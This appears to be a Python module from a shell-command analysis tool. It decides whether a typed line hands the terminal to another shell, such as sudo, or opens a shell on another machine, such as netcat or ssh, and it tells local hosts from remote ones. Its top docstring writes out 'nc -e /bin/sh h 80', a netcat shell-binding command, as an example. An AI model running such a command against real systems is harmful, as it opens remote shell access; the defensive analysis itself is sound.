"""What a typed line does to its terminal. An invocation of the class `shell-changer` that is given a command to run in
the pod hands the terminal to that (`sudo id`), and one given none keeps it (`sudo -i`). One of the class `remote-shell`
keeps it either way: what it is given runs on its connection, so `nc -e /bin/sh h 80` drives no shell on another machine
and `nc h 80` does."""
from __future__ import annotations

from collections.abc import Callable, Iterator
from itertools import groupby

from magi.addresses import literal
from magi.exec.extract.arguments import Exact
from magi.exec.extract.hosts import slot_hosts
from magi.exec.extract.resolve import program, resolve, row
from magi.exec.extract.specs import Row
from magi.exec.extract.walk import Invoked, Line, pipe_feeds


def _takers(line: Line) -> Iterator[tuple[tuple[int, ...], str, tuple[Row, Invoked] | None]]:
    """What takes the terminal of `line`: (its place, of two the greater runs last; the first program its command puts in
    front; a client given nothing to run in the pod, else None). A text there left open or too deep counts as taking it."""
    ran = {t: list(vs) for t, vs in groupby(line.invocations(), lambda v: v.text)}
    places: dict[int, tuple[int, ...]] = {}              # each text read at the terminal, by the commands that hold it
    first: dict[tuple[int, int], str] = {}
    away: set[tuple[int, int] | None] = set()            # the commands whose words another machine or a client reads
    fed: set[tuple[int, int] | None] = set()             # the commands whose stdin is not the terminal
    for t, held in enumerate(line.texts):
        if held.by and (held.by[0] not in places or held.by in away):
            continue
        at = places[t] = () if held.by is None else (*places[held.by[0]], held.by[1])
        if held.deep or held.read is not None and held.read.open:
            yield (*at, len(held.read.commands) if held.read else 0), "", None
        piped = set(pipe_feeds(held.read).values()) if held.read else ()
        for v in (v for v in ran.get(t, ()) if (t, v.command.index) not in away):
            i, c, k = v.invocation, v.command, (t, v.command.index)
            if held.by in fed or c.index in piped or c.stdin and c.stdin.span or any(r.op == "<" for r in c.redirections):
                fed.add(k)
            r, p = row(i.name), program(i.name, v.words[i.word + 1:])
            remote = r is not None and r.has("remote-shell")
            if remote or v.classed("shell-changer"):
                alone = i == resolve(v.words)[-1] and not any(g.where == "here" and g.shell for g in i.lines)
                client = first.setdefault(k, i.name)
                if remote or alone:
                    yield (*at, c.index), client, (r, v) if r is not None and remote and alone else None
            elif p is not None and p.how == "stdin" and k not in fed:
                yield (*at, c.index), "", None
            if remote or any(g.where != "here" or g.shell == "none" for g in i.lines):
                away.add(k)


def shell_changes(line: Line) -> bool:
    """Whether `line` hands the terminal to another shell or program, so that lines typed after it do not reach the shell
    whose variables were traced. A command it does not spell (`sudo $CMD`) hands over nothing."""
    return any(True for _ in _takers(line))


def remote_shell(line: Line, is_self: Callable[[str], bool] | None = None) -> str:
    """The client in `line` that opens a shell on another machine in the terminal, or the wrapper that runs it (sshpass),
    "" for none: lines typed after it may run there. The last that takes the terminal decides."""
    _, client, out = max(_takers(line), key=lambda taker: taker[0], default=((), "", None))
    return client if out is not None and _elsewhere(*out, is_self) else ""


def _elsewhere(r: Row, v: Invoked, is_self: Callable[[str], bool] | None) -> bool:
    """Whether client `v` of row `r` opens a shell on another machine: a host it names is not the pod itself, or it listens
    (`nc -l`). An unknown host (a variable) counts as local, so the pod's files stay checked."""
    return any(any(arg.option in w.names and "remote-shell" in w.classes for w in r.variants)
               or not all(_local_host(h, is_self) for h in hosts)
               for arg, _slot, hosts in slot_hosts(r.names[0], Exact(v.words, v.invocation.word + 1), False, True))


def _local_host(host: str, is_self: Callable[[str], bool] | None) -> bool:
    h = host.strip("[]").lower()
    if not h or "$" in h or "`" in h or h == "localhost" or h.endswith(".localhost"):
        return True
    a = literal(h)
    return a is not None and (a.is_loopback or a.is_unspecified) or bool(is_self and is_self(h if a is None else str(a)))
